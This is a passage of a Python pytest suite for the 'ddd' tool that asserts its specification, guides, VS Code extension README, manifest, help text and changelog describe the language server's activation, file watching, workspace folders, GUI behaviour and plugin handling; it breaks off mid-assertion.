
class TestTheExtensionStartsTheServerForADescription:
    """10:M7, B9-32. The extension is activated on any json document, since a description opened
    outside a folder, or created after the window opened, is announced by nothing else; and it
    started the server at once, so every trusted workspace that opened a json file ran ``ddd lsp``,
    and showed the error of a ``ddd`` not installed. It starts the server once a description is
    open or the workspace holds one, and not before."""

    SAID: ClassVar[dict[str, tuple[str, str]]] = {
        "SPEC.md": (
            SPEC,
            "It starts the server once a description file is open or the workspace holds one, so "
            "that a json file of another name starts nothing.",
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            "It starts the server once a description file is open or the workspace holds one, so "
            "that a json file of another name starts nothing,",
        ),
        "editors/vscode/README.md": (
            (EXTENSION / "README.md").read_text(encoding="utf-8"),
            "It starts the server once a `*.ddd.json` is open or the workspace holds one, so a "
            "json file of another name starts nothing,",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_when_the_extension_starts_the_server(self, page: str) -> None:
        text, phrase = self.SAID[page]
        assert phrase in flattened(text), f"{page} no longer says: {phrase!r}"

    def test_the_manifest_keeps_both_ways_of_being_activated(self) -> None:
        """Activated by the workspace alone, the extension would not start for a description
        opened outside a folder, or created after the window opened: which document is a
        description is the extension's to decide once it runs (``config.ts``)."""
        manifest = json.loads((EXTENSION / "package.json").read_text(encoding="utf-8"))
        assert manifest["activationEvents"] == [
            "workspaceContains:**/*.[dD][dD][dD].[jJ][sS][oO][nN]",
            "onLanguage:json",
        ]


class TestTheServerWatchesWhatItReads:
    """10:M8, decision 10.6. The watcher was the extension's, so an editor launching the server
    itself heard of no file changed behind it, and it watched the descriptions alone, so a configure
    rewriting only a build record left the old severities on screen. The server asks the client to
    watch both, and the extension watches nothing of its own: two watchers send every change
    twice."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "The server asks the client to watch every description file and every build record "
                "of the workspace, `**/*.[dD][dD][dD].[jJ][sS][oO][nN]` - every `*.ddd.json` in "
                "any case, a range of characters for each letter - and `**/ddd-build.json`, once "
                "the client has said it is initialized, wherever the client announced that it "
                "takes such a registration while the session runs; a client that did not is asked "
                "for nothing, and a file changed behind the editor's back is read again at the "
                "next open or save.",
                "A description the client reports changed is checked again where its findings are "
                "on screen or a check ran from it, whatever is open, and while no document is "
                "open whether they are or not:",
                "A change of a build record is a change of which projects there are and of their "
                "severities: the records are searched for again, and the open documents and every "
                "file whose findings are on screen are checked again under them. A record is never "
                "checked as a description, nor is any other file the client reports that is not "
                "one.",
                "The client's answer to a request of the server's - a message carrying an `id` and "
                "no `method` - is answered with nothing.",
                "everything a reader sees is the tool's answer, and the server asks the client "
                "itself for what it needs to hear of the files,",
            ),
            (
                "and hears of a file changed behind the editor's back",
                "or, while no document is open, every file whose findings are on screen",
            ),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "reported on open, on save, and when a description file or a build record changes "
                "on disk - a build writes them and a branch switch rewrites them all, and neither "
                "is something a document event would report.",
                "The server asks the editor to watch every description file and every build record "
                "of the workspace, once the editor has said it is initialized, where its client "
                "takes such a registration while the session runs, as VS Code's does; a client "
                "that does not is asked for nothing, and a file changed behind it is read again at "
                "the next open or save. A description changing is checked again where its findings "
                "are on screen or a check ran from it, whatever is open, and while none is open "
                "whether they are or not:",
                "A build record changing is a change of which projects there are and of their "
                "severities: the open documents and every file whose findings are on screen are "
                "checked again under the records as they now read.",
                "watches nothing itself: the server asks for the watcher it needs, as it asks any "
                "other editor that announced it takes such a registration while the session runs.",
            ),
            (
                "when the editor reports that a description file it watches changed",
                "and hears of a file changed behind it",
                "as it asks any other editor.",
                "or, while none is open, every file whose findings are on screen",
            ),
        ),
        "editors/vscode/README.md": (
            (EXTENSION / "README.md").read_text(encoding="utf-8"),
            (
                "Findings appear on open, on save, and when a description or a build record "
                "changes on disk, for **every** file of the project",
                "watches nothing itself: the server asks VS Code to watch the descriptions and the "
                "build records, as it asks any editor that announced it takes such a registration "
                "while the session runs.",
                "works the same in any editor that can start a language server and watch the files "
                "it asks for",
            ),
            ("Findings appear on open and on save,", "build records, as it asks any editor."),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_the_server_watches(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"

    def test_the_extension_watches_nothing_of_its_own(self) -> None:
        """The server registers the watcher with the client; one the extension made as well would
        send every change twice."""
        source = (EXTENSION / "src" / "extension.ts").read_text(encoding="utf-8")
        assert not re.search(r"createFileSystemWatcher\s*\(", source)
        assert not re.search(r"fileEvents\s*:", source)

    def test_a_change_of_a_setting_takes_a_restart(self) -> None:
        """Both settings are read once, when the server is started (``start()``), and nothing said
        so of the executable."""
        for setting in ("ddd.buildDirectories", "ddd.executable"):
            assert (
                "A change takes effect once the server is restarted: **DDD: Restart Language "
                "Server**." in extension_setting(setting)
            )
        said = flattened(EDITOR_INTEGRATION)
        assert (
            "set it to an absolute path to use the interpreter of a virtual environment. A change "
            "takes effect once the server is restarted." in said
        )
        assert (
            "| `ddd.executable` | the `ddd` command; a bare name is looked up on the PATH. A "
            "change takes a restart: **DDD: Restart Language Server** |"
        ) in flattened((EXTENSION / "README.md").read_text(encoding="utf-8"))
        assert (
            "The command is **DDD: Restart Language Server**, for picking up a newly installed "
            "tool, or a change of the settings, without reloading the window."
        ) in flattened(EDITOR_INTEGRATION)


class TestTheFoldersAreFollowed:
    """10:M10, B9-33. A folder added after the start was not followed, a relative ``-b`` was read
    against the directory the server was started in, which VS Code makes its first folder, and the
    pages said a relative one was read against "the workspace folder". It is read against each, a
    folder added later included."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "or, unconfigured, the conventional directories `build`, `out` and `cmake-build-*` "
                "under each workspace folder,",
                "Each record found is counted under the path it resolves to, and once however many "
                "folders reach it,",
                "the server walks from the file's directory up to the workspace folder holding it",
                "takes the build directories as repeatable `-b` arguments, a relative one read "
                "against each workspace folder, or against the server's working directory while "
                "the client names none;",
                "The workspace folders are those the client names at `initialize`, and those it "
                "adds and removes while the session runs, which the server says it follows: a "
                "folder added is searched as one named from the start, its build records found and "
                "the open documents checked again, and a folder removed is answered as if it had "
                "never been named - what was published under it alone is withdrawn, and an open "
                "document under it is checked as one outside every folder.",
            ),
            ("a relative one read against the server's working directory;",),
        ),
        "docs/editor_integration.rst": (
            EDITOR_INTEGRATION,
            (
                "``cmake-build-*`` under each workspace folder are. A relative ``-b`` path is read "
                "against each workspace folder, which is what makes a bare ``build`` mean the one "
                "beside the sources of each, a folder added later included, and against the "
                "directory the server was started in only while the editor names no folder.",
                "Each record is counted under the path it resolves to, and once however many "
                "folders reach it,",
                "the server walks from the file's directory up to the workspace folder holding it",
                "The workspace folders are those the editor names when it starts the server, and "
                "those it adds and removes afterwards, which the server says it follows: a folder "
                "added is searched as one named from the start, its build records found and the "
                "open documents checked again; a folder removed is answered as if it had never "
                "been named - what was published under it alone is withdrawn, and an open "
                "document under it is checked as one outside every folder.",
                "a relative entry is read against each workspace folder. Left empty, the "
                "conventional build directory names in each workspace folder are searched. A "
                "change takes effect once the server is restarted.",
            ),
            (
                "relative to the directory the server was started in",
                "which is where the extension starts the server",
            ),
        ),
        "editors/vscode/README.md": (
            (EXTENSION / "README.md").read_text(encoding="utf-8"),
            (
                "a relative entry is read against each workspace folder. Empty searches the usual "
                "names in each workspace folder. A change takes a restart: **DDD: Restart Language "
                "Server**",
            ),
            ("a relative entry is relative to the workspace folder",),
        ),
        "editors/vscode/package.json": (
            extension_setting("ddd.buildDirectories"),
            (
                "A relative path is read against each workspace folder. Leave empty to search the "
                "usual build directory names in each workspace folder.",
            ),
            ("where the server is started",),
        ),
        "ddd lsp --help": (
            option_help("lsp", "-b"),
            (
                "A relative one is read against each workspace folder, and without one the usual "
                "build directory names are searched in each, the directory the server is started "
                "in standing for the folders while the editor names none",
            ),
            ("next to the workspace",),
        ),
        "docs/faq.rst": (
            (ROOT / "docs" / "faq.rst").read_text(encoding="utf-8"),
            (
                "the ones named with ``-b`` (the ``ddd.buildDirectories`` setting in VS Code), a "
                "relative one read against each workspace folder, or the conventional directory "
                "names in each workspace folder.",
            ),
            ("conventional directory names next to the workspace",),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_the_folders_are_followed(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"

    def test_the_changelog_says_what_a_relative_build_directory_means_now(self) -> None:
        """The meaning of an option is the public interface the changelog's preamble names: the
        entry, and the opening's item naming it, say what an editor started elsewhere migrates."""
        said = flattened(UNRELEASED)
        claims = {
            "the entry": "* **A relative `ddd lsp -b` is read against each workspace folder.** It "
            "was read against the directory the server was started in,",
            "the entry, what it reads": "The server now reads a relative `-b` against each folder "
            "the client names, those it adds while the session runs among them, and against the "
            "directory it was started in only while the client names none; a record two folders "
            "reach is counted once.",
            "the entry, its migration": "An editor that starts `ddd lsp -b <dir>` from a directory "
            "that is none of its workspace folders, meaning that directory, names it absolute.",
            "the entry, the extension": "A relative entry of the extension's "
            "`ddd.buildDirectories` means what it did in a workspace of one folder, and in one of "
            "several finds the build beside each.",
            "the opening's item": '- "A relative `ddd lsp -b` is read against each workspace '
            'folder": an editor that starts `ddd lsp -b <dir>` from a directory that is none of '
            "its workspace folders, meaning that directory, names it absolute.",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the changelog no longer says {missing}"


class TestWhatTheTypesTabAndTheRangeFieldsSend:
    """3:I1. A change of a type is asked of the models as the entry would be left, and refused in
    their words where the loader would refuse the file; and the two fields of a range send the
    digits typed, where they sent the doubles the page read. The guide to ``ddd gui`` and the
    developer page say so."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...]]]] = {
        "docs/gui.rst": (
            GUI_GUIDE,
            (
                "A value the type's entry would not load with - a datatype that is none, a "
                "maximum below its minimum, a factor of 0 - is refused there before it is planned, "
                "in the words ``ddd check`` files it in, since a types file that does not load "
                "takes every type it declares with it.",
                # A refusal the entry carries already is its own, and no change's.
                "A type ``ddd check`` refuses already is not refused again for it: a change that "
                "leaves that refusal as it was is planned, the value a row holds among them, and "
                "so is one that mends it.",
                "A bound is sent in the digits it was typed in, ``1e3`` as ``1e3`` and ``12.50`` "
                "as ``12.50``, a float's given a point where it was typed whole.",
            ),
        ),
        "docs/developer_documentation.rst": (
            PAGES["docs/developer_documentation.rst"],
            (
                "A key set is asked of the models as the entry would be left, as ``settled_at`` "
                "asks of a definition: ``ddd.models.type_problem`` validates the entry by its "
                "``type`` and, for a scalar type stating no limits, holds the limits its datatype "
                "and conversion derive finite, as the analysis does, and ``set_key`` refuses what "
                "it refuses, ``invalid``, in the models' words.",
                "It is asked of the entry as it stands too, and an answer the change leaves as it "
                "was refuses nothing: a type the analysis refuses already is planned a change "
                "leaving that refusal as it was, and one mending it.",
            ),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_a_type_s_plan_refuses_and_a_range_sends(self, page: str) -> None:
        text, phrases = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestWhereLimitsNobodyStatesAreWritten:
    """3:I2. A reader leaves its limits to the producer, and a settlement of limits that no
    declaration states left them to nobody: the panel said there was nothing to change. The
    producer states them now, and a variable nobody produces is refused them. The guide to
    ``ddd gui`` says so."""

    def test_the_guide_says_the_producer_takes_them(self) -> None:
        assert (
            "settles one on every declaration at once. Limits that no declaration states are "
            "written on the producer - on each of two, where two produce the variable - its "
            "readers leaving them to it as ``ddd check`` reads them; a variable no declaration "
            "produces is refused them, since none is the one to state them."
        ) in flattened(GUI_GUIDE)


class TestATypeAndWhatItFixesAreOneThing:
    """14:I3. The guide to ``ddd gui`` says when the ``typename`` row disagrees, as ``ddd check``
    reads the declarations."""

    def test_the_guide_says_the_typename_row_disagrees_between_two_types(self) -> None:
        assert (
            "A declaration naming a type and one spelling what that type fixes agree, as "
            "``ddd check`` reads them: the ``typename`` row disagrees only where two "
            "declarations name different types, and a unit of no text beside none is no "
            "disagreement."
        ) in flattened(GUI_GUIDE)


class TestTheLinesCountEachStatementOnce:
    """14:M1, decision 14.3. A disagreement is filed on each of the files it concerns, and the
    line above the Findings tab's table counted it on each, as the Compare tab's did a baseline's:
    their totals were not the commands', and no page said they differ. Every line above a table of
    findings counts each finding once now, the tables still holding it on each file, and the
    guide to ``ddd gui`` says so."""

    def test_the_guide_says_a_disagreement_is_counted_once(self) -> None:
        said = flattened(GUI_GUIDE)
        assert (
            "The Findings and Compare tabs list a disagreement on each file it concerns, as the "
            "component table counts it on each, and the line above each of the three tables "
            "counts it once, as ``ddd check`` and ``ddd compare`` do."
        ) in said
        assert "the line above either table" not in said


class TestTheGuideSaysWhatThePageIsTold:
    """14:M7, 14:M11, 14:M8. What the page is told of an analysis that raised, of a build record
    this DDD cannot use, and of an entry repeating a name, which the guide to ``ddd gui`` says
    where the terminal and the state say it."""

    def test_the_guide_says_a_failed_analysis_is_printed_and_carried(self) -> None:
        assert (
            "An analysis that raises - a plugin failing while the project is read, say - is "
            "printed in the terminal ``ddd gui`` runs in, ``ddd gui: analysing the project "
            "failed:`` and its reason, and the state the page reads carries the same reason until "
            "an analysis succeeds: the revision before it stands meanwhile, or none, and the next "
            "poll asks for another analysis."
        ) in flattened(GUI_GUIDE)

    def test_the_guide_says_a_refused_record_is_told_in_the_terminal_s_own_line(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The line the guide quotes is the one the server prints for a record one format past
        the one this version reads, its path aside: both follow the code."""
        from ddd.build_info import BUILD_INFO_FORMAT
        from ddd.lsp.discovery import load_builds

        said = flattened(GUI_GUIDE)
        assert (
            "A build record this DDD cannot use - written by a newer DDD, or naming a check this "
            "one has not got - applies its severities to no analysis: the start page lists it "
            "with its reason, as the language server logs one, the state the page reads carries "
            "it beside the open project's revision, and the terminal is told of it once, and "
            "again whenever its reason changes"
        ) in said
        record = tmp_path / "ddd-build.json"
        record.write_text(json.dumps({"format": BUILD_INFO_FORMAT + 1}), encoding="utf-8")
        refused: dict[Path, str] = {}
        assert load_builds([record], refused) == []
        gui_session.Session(tmp_path)._tell_refused([(record, refused[record])])
        line = capsys.readouterr().err.strip()
        shown = line.replace(str(record), "/home/you/project/build/ddd/fw/ddd-build.json")
        assert f"``{shown}``" in said

    def test_the_guide_says_a_repetition_is_listed_and_counted_at_both_places(self) -> None:
        said = flattened(GUI_GUIDE)
        assert (
            "An entry repeating a name declared before it, which the analysis leaves out, is that "
            "name's: the repetition, filed at the entry and again at the first, is listed on that "
            "name's panel and counted on its row at both, as the Units tab lists a unit listed "
            "twice."
        ) in said
        assert (
            "A type a second file declares again is the first's, as a repeated entry of a shared "
            "file is: the repetition is listed on its panel and counted on its row at both places "
            "it is filed."
        ) in said


class TestTheGuideSaysWhatTheGraphDraws:
    """14:M10. A description of the project whose text does not parse is drawn on the Graph as the
    component it may be, named by its file and not loaded, and the guide to ``ddd gui`` says so
    where it says what the project opens on."""

    def test_the_guide_says_a_description_that_does_not_parse_is_a_module(self) -> None:
        assert (
            "The project opens on a graph of its modules - its components, and each description "
            "of it but its own whose text does not parse, which no reading tells from one, named "
            "by its file and drawn as not loaded - an arrow per pair coloured by the worst "
            "disagreement between them,"
        ) in flattened(GUI_GUIDE)


class TestEveryPageNamesTheProjectOpen:
    """15:I3. The server has one project open at a time, and a page asked which as it loaded or
    opened one, and never again: once another page opened another project, it went on naming the
    first while it drew the second. A page names the project the state it follows is of now, by
    its description's file until the session, asked again, names it, and the guide to ``ddd gui``
    says so where it said the name was kept from then on."""

    def test_the_guide_says_every_page_names_the_project_opened_last(self) -> None:
        said = flattened(GUI_GUIDE)
        assert (
            "Opening a project answers at once with its name, read from its description as it "
            "stands and kept in the heading until another project is opened, in that page or "
            "another: the server has one project open at a time, and every page names the new one "
            "from then on, by its description's file until the server has said its name."
        ) in said
        assert "kept in the heading from then on" not in said


class TestTwoFilesOfOneNameAreToldApartOnThePage:
    """16:M15. Two components of one name in two folders were two rows of one name in the Findings
    tab's File column, one name in a plan's consequence and in the lines a change prints, and the
    filter and the banner's links led to the findings of both. The guide to ``ddd gui`` says that
    each is named by as much of its path as tells it apart, and that the filter matches the name
    drawn."""

    def test_the_guide_says_where_they_are_told_apart_and_that_the_filter_matches(self) -> None:
        said = flattened(GUI_GUIDE)
        assert (
            "a finding, asked of the server, by its check, its words or its file's name as the "
            "File column draws it - by its own name, and by as much of its path as tells it apart "
            "from another file of that name - and says how many rows it leaves of how many."
        ) in said
        assert (
            "A text that is a whole name the File column draws leaves that file's findings, and of "
            "every other file only those whose check or words hold it, where part of a name is "
            "found wherever it stands."
        ) in said
        assert (
            "The Findings tab's File column, a plan's consequence and the lines a change prints "
            "name two files of one name in different folders by as much of their paths as tells "
            "them apart."
        ) in said


class TestEveryPageSaysWhatItCannotShow:
    """16:I9. While a file did not load, every page was drawn from the files that did, and only the
    Findings tab said so: the Graph read "no dictionary" over modules with no arrow, naming neither
    file nor cause. Why the last analysis failed and which build records this DDD cannot use were
    in the state and on no page, a first analysis that failed reading as analysing for good. The
    guide to ``ddd gui`` says that every page of the project says all three under its masthead,
    and that nothing stands in a tab's place once the first analysis failed. A failed analysis is
    tried again at each poll, about a second apart, whether a file changed or not: the guide says
    so, while ``ddd gui`` runs, and not that the next change of a file asks for another."""

    def test_the_guide_says_every_page_says_it_under_the_masthead(self) -> None:
        said = flattened(GUI_GUIDE)
        assert (
            "Every page of the open project, a component's among them, says under its masthead "
            "why the last analysis failed, and, while ``ddd gui`` runs, that it tries again about "
            "every second until one succeeds; the files that did not load, each named as a "
            "refusal names it and leading to the Findings tab filtered by the name its File column "
            "draws it by, where the finding saying why is listed - past four, three of them and a "
            "count of the rest, "
            "which leads to the Files tab; and each build record this DDD cannot use, by its path "
            "from the project's directory, with its reason. While a file did not load, the "
            "Graph's line on a project with no dictionary names it as the cause."
        ) in said
        assert "that the next change of a file it reads asks for another" not in said

    def test_the_guide_says_nothing_stands_in_a_tab_s_place_once_it_failed(self) -> None:
        """15:M1: nor once ``ddd gui`` has stopped before the first analysis landed, which its own
        banner says: no analysis is on its way then."""
        said = flattened(GUI_GUIDE)
        assert (
            "Until the first analysis lands, ``Analysing the project…`` stands where the tab's own "
            "content goes, and nothing does once one has failed or ``ddd gui`` has stopped, which "
            "a banner under the masthead says."
        ) in said
        assert (
            "What needs the analysis is refused before then, saying ``the open project has not "
            "been analysed yet``."
        ) in said
        assert "stands where the tab's own content goes, until the first analysis lands" not in said
        assert "nothing does once one has failed, which the banner under the masthead" not in said


class TestLimitsAreOneValueExactly:
    """3:M9. ``same_value`` read each bound of a range as the double nearest it, so that two
    maxima past 2^53 ``ddd check`` files apart were one value to the panel and to every fix. The
    developer page, which says what it compares, says it compares them exactly."""

    def test_the_developer_page_says_limits_are_compared_exactly(self) -> None:
        assert (
            "limits as the numbers they resolve to, compared exactly as ``definition-mismatch`` "
            "compares them and never as the doubles nearest them,"
        ) in flattened(PAGES["docs/developer_documentation.rst"])


class TestAPluginChangedUnderDddGui:
    """14:I4, decision 14.2. A module is imported once per process, so a plugin saved with other
    bytes once ``ddd gui`` imported it was analysed as its old code, and nothing a reader of ``ddd
    gui`` met said so. It files ``plugin-changed`` on the plugin's file, a check of its own, until
    it is restarted or the file holds the bytes it was imported from again, and the pages say so:
    what it is, that ``ddd check`` never files it, and the edits nothing tells - a module a plugin
    imports, and a plugin named as a module."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "A module is imported once per process; an edit takes effect in the next run, and "
                "in the editor and in `ddd gui` after the server is restarted, which `ddd gui` "
                "says meanwhile with `plugin-changed` on the file of a plugin named by its path. A "
                "module a plugin imports is not watched, and a plugin named as a module is not "
                "compared, so an edit of either takes the restart unsaid.",
                "- `plugin-changed`: filed by `ddd gui` alone, on the file of a plugin named by "
                "its path ([section 3.11](#311-plugins)) that holds other bytes than the server "
                "imported it from. A module is imported once per process, so the server goes on "
                "running the old code until it is restarted, and every finding of an analysis "
                "after the edit is that code's: an error by default, for that reason. The same "
                "bytes written again are no change, and `ddd check`, which imports every plugin "
                "afresh, never files it.",
                "`plugin-not-found` and `plugin-invalid` have a fixed severity, because a project "
                "cannot be interpreted without the plugins it names.",
                "and says how many the project has of its own. While `plugin-changed` stands as an "
                "error, as it does by default, the tab counts it as one of the open project's own "
                "errors, so its verdict is a refusal until the server is restarted or the plugin's "
                "file holds the bytes it was imported from again, where the commands, which import "
                "every plugin afresh, never file it.",
            ),
            (
                "an edit takes effect in the next run, and in the editor after the server is",
                "Both checks have a fixed severity",
                "that code's: an error for that reason.",
                "While `plugin-changed` stands, the tab counts it",
            ),
        ),
        "docs/gui.rst": (
            GUI_GUIDE,
            (
                "the answer says how many errors the project has of its own. While "
                "``plugin-changed`` stands as an error, as it does by default, it is one of them, "
                "so the verdict is a refusal until the server is restarted or the plugin's file "
                "holds the bytes it was imported from again, where ``ddd compare``, which imports "
                "every plugin afresh, never files it.",
                "A plugin named by its path that changed since the server imported it is reported "
                "with ``plugin-changed`` on its file, an error by default: a module is imported "
                "once per process, so the server goes on running the old code until it is "
                "restarted. A module a plugin imports is not watched, and a plugin named as a "
                "module is not compared, so editing either takes a restart unsaid.",
            ),
            (
                "While ``plugin-changed`` stands it is one of them,",
                "on its file, an error: a module",
            ),
        ),
        "docs/plugins.rst": (
            PAGES["docs/plugins.rst"],
            (
                "editing the plugin file only takes effect the next time a process starts. ``ddd "
                "gui`` says so, with ``plugin-changed`` on the file of a plugin named by its path "
                "that changed since it imported it, until it is restarted or the file holds the "
                "bytes it was imported from again; a module a plugin imports is not watched, and a "
                "plugin named as a module is not compared, so editing either takes a restart "
                "unsaid.",
            ),
            (
                "only takes effect the next time a process starts. A ``.py`` plugin",
                "says so until it is restarted, with",
            ),
        ),
        "ddd.gui.session": (
            gui_session.__doc__ or "",
            (
                "the revision carries ``plugin-changed`` on the plugin's file, an error by "
                "default, until ``ddd gui`` is restarted or the file holds the bytes it was "
                "imported from again (:func:`_tell_changed_plugins`).",
            ),
            ("on the plugin's file, an error, until",),
        ),
        "docs/consistency_checks.rst": (
            CONSISTENCY_CHECKS,
            (
                "* - ``plugin-changed`` - error - filed by ``ddd gui`` alone, on the file of a "
                "plugin named by its path that holds other bytes than the server imported it "
                "from. A module is imported once per process, so the server goes on running the "
                "old code until it is restarted, and every finding of an analysis after the edit "
                "is that code's. The same bytes written again are no change, and ``ddd check``, "
                "which imports every plugin afresh, never files it. A module a plugin imports is "
                "not watched, and a plugin named as a module is not compared (see "
                ":doc:`plugins`).",
            ),
            (),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_ddd_gui_tells_it_and_what_nothing_tells(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"

    def test_the_registry_says_it_in_one_line(self) -> None:
        """``ddd checks`` prints it, and the language server's and ``ddd gui``'s readers meet it
        there first."""
        assert CHECKS["plugin-changed"].description == (
            "a plugin named by its path changed since ddd gui imported it, so ddd gui runs the "
            "old code until it is restarted"
        )

    def test_the_check_reference_opens_on_the_listing_as_ddd_checks_prints_it(
        self, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The page shows the head of ``ddd checks``, in the registry's order, ``plugin-changed``
        beside the two other checks a plugin's load files."""
        assert main(["checks"]) == EXIT_OK
        printed = capsys.readouterr().out.splitlines()
        block = CONSISTENCY_CHECKS.split("   $ ddd checks\n", 1)[1].split("\n   ...\n", 1)[0]
        shown = [line.removeprefix("   ") for line in block.splitlines()]
        assert shown == printed[: len(shown)]
        assert [line.split()[0] for line in shown[8:11]] == [
            "plugin-not-found",
            "plugin-invalid",
            "plugin-changed",
        ]

    def test_the_compare_rule_s_docstrings_say_the_tab_counts_it_where_no_command_files_it(
        self,
    ) -> None:
        """The tab's verdict counts the project's own errors as ``ddd compare`` does, and ``ddd
        gui`` alone files ``plugin-changed``: what SPEC 4.1 and the ``ddd gui`` row say of it, the
        docstrings saying that verdict is the commands' say too."""
        said = {
            "Compared.own_errors": flattened(inspect.getsource(Compared)),
            "_own_errors": flattened(_own_errors.__doc__ or ""),
            "CompareReply.verdict": flattened(
                CompareReply.model_fields["verdict"].description or ""
            ),
        }
        phrases = {
            "Compared.own_errors": (
                "is told why. ``plugin-changed`` is among them while it stands as an error, which "
                "no command files: the verdict then refuses where ``ddd compare`` may not, until "
                "the server is restarted or the plugin's file holds the bytes it was imported "
                "from again."
            ),
            "_own_errors": (
                "and so what ``ddd check`` exits 1 on, save ``plugin-changed`` while it stands as "
                "an error, which ``ddd gui`` alone files."
            ),
            "CompareReply.verdict": (
                "as the exit code of ``ddd compare`` and ``ddd check --baseline`` answers, save "
                "while ``plugin-changed`` stands as an error among the project's own, which "
                "neither command files: the verdict then refuses where they may not, until the "
                "server is restarted or the plugin's file holds the bytes it was imported from "
                "again."
            ),
        }
        missing = [name for name, phrase in phrases.items() if phrase not in said[name]]
        assert not missing, f"no longer said of plugin-changed by {missing}"


class TestAModelReadsBackItsOwnDump:
    """19:I1, decision 19.2. A block reaches the dictionary as its model's dump, by alias and for a
    round trip, and a hook reading a block from the dictionary validates that dump again: the
    pages say how a block is dumped, that a model reads its dump back, and that a hook reading a
    block itself reads it by alias. The worked example, which a plugin is copied from, says so
    where it reads one."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                'A block in resolved form is its model\'s dump, `model_dump(mode="json", '
                "by_alias=True, round_trip=True)`: validated, with its defaults filled in, keyed "
                "by alias as the file keys it, without the model's computed fields, and with a "
                "`Json` field written back as json text.",
                "A hook reading a block from the dictionary validates that dump, by alias as the "
                "loader reads the file, so a plugin's model has to read back its own dump.",
            ),
            ("and without the model's computed fields.",),
        ),
        "docs/plugins.rst": (
            PAGES["docs/plugins.rst"],
            (
                "A model reads back its own dump. A block is dumped with "
                '``model_dump(mode="json", by_alias=True, round_trip=True)``: a field with an '
                "alias is keyed by it, as the file and the published schema key it, and "
                "``round_trip`` leaves every ``@computed_field`` out and writes a ``Json`` field "
                "back as json text, so that a model forbidding extra keys reads the dump of a "
                "block as it read the block.",
                "A hook reading a block itself - ``Entry.model_validate(block)``, as the worked "
                "example does - reads it by alias, as the loader reads a file.",
            ),
            (),
        ),
        "examples/plugins/ddd_layout.py": (
            (ROOT / "examples" / "plugins" / "ddd_layout.py").read_text(encoding="utf-8"),
            (
                "A block in the dictionary is ``Entry``'s own dump - by alias, keyed as the file "
                "keys it - and a model reads back its own dump, so ``model_validate`` reads the "
                "block as the loader read the file.",
            ),
            (),
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_a_model_reads_back_its_own_dump(self, page: str) -> None:
        text, phrases, stale = self.SAID[page]
        said = flattened(text)
        for phrase in phrases:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        for phrase in stale:
            assert phrase not in said, f"{page} still says: {phrase!r}"


class TestAHookIsHandedTheSettingsTheProjectStates:
    """19:I1. A hook over a project is handed the settings validated from the block the project
    states, and only a comparison of an archived dictionary validates the block it carries: the
    pages say which block each hook's settings come from, and what a model that does not read
    back its own dump meets where its dump is read: a failure where it cannot validate the dump,
    and where the dump validates into another value, a value nobody stated and no failure."""

    SAID: ClassVar[dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]]] = {
        "SPEC.md": (
            SPEC,
            (
                "The settings a hook is handed are not read back from the dictionary: each hook "
                "over a project is handed a shallow copy of the instance the block the project "
                "states was validated into against the plugin's project model, once, while the "
                "files were read - the instance the dictionary's dump of them is written from, so "
                "that a default drawn afresh is drawn once - and only a comparison whose candidate "
                "is an archived dump validates the block the dump carries,",
                "so that the settings of a model which does not read back its own dump fail, or "
                "differ, only there: one that cannot validate its dump is a usage error naming the "
                "plugin, and one whose dump validates into another value - a validator changing "
                "what it is given and taking what it handed back - reads a value nobody stated.",
                "A hook **should not** change its settings: a field it assigns is its own copy's, "
                "but a value it changes in place is the instance's, seen by the hooks after it "
                "and, in `ddd gui`, by every comparison of the revision while the revision "
                "stands.",
            ),
            (
                "handed the block the project states, validated against the plugin's project "
                "model once",
                "does not read back its own dump fail only there, a usage error naming the plugin",
                "and one whose validator changes what it is given reads a value nobody stated",
                "validated against the plugin's project model, and only a comparison",
            ),
        ),
        "docs/plugins.rst": (
            PAGES["docs/plugins.rst"],
            (
                "``settings``, the block the project states, validated against ``project_model`` "
                "(built from ``{}`` when the project states none, ``None`` for a plugin without "
                "one);",
                "``settings``, the candidate's, from the block its project states or the one an "
                "archived candidate carries;",
                "Over a project, the settings a hook is handed are never read back from the "
                "dictionary: ``settings`` is validated from the block the project states, once, "
                "while the files are read: the dictionary's dump of the settings is written from "
                "that instance, and every hook of the run is handed a shallow copy of it "
                "(``model_copy()``), so a default drawn afresh at each validation - a time, a uuid "
                "- is drawn once.",
                "A hook should not change its settings: a field it assigns is its own copy's, but "
